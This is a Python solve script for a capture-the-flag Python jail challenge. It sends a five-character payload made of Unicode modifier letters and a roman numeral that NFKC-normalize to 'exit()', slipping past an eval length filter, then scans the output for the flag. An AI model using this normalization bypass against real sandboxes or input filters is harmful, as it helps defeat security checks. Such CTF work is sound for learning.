import sys

# Payload: 5 code points. NFKC-normalized identifier "exit" + "()".
#   U+1D49 (modifier e) -> "e", U+217A (small roman numeral eleven) -> "xi",
#   U+1D57 (modifier t) -> "t"   => eval("exit()") => SystemExit => flag printed.
# The server only evaluates the first 5 characters of the line.
PAYLOAD = "ᵉⅺᵗ()"


def main() -> None:
    sys.stdout.buffer.write((PAYLOAD + "\n").encode("utf-8"))
    sys.stdout.buffer.flush()
    data = sys.stdin.buffer.read().decode("utf-8", "replace")
    found = False
    for line in data.splitlines():
        if "Alpaca{" in line:
            print(line.strip(), file=sys.stderr)
            found = True
    if not found:
        print("no flag line found; raw output follows", file=sys.stderr)
        print(data, file=sys.stderr)


if __name__ == "__main__":
    main()
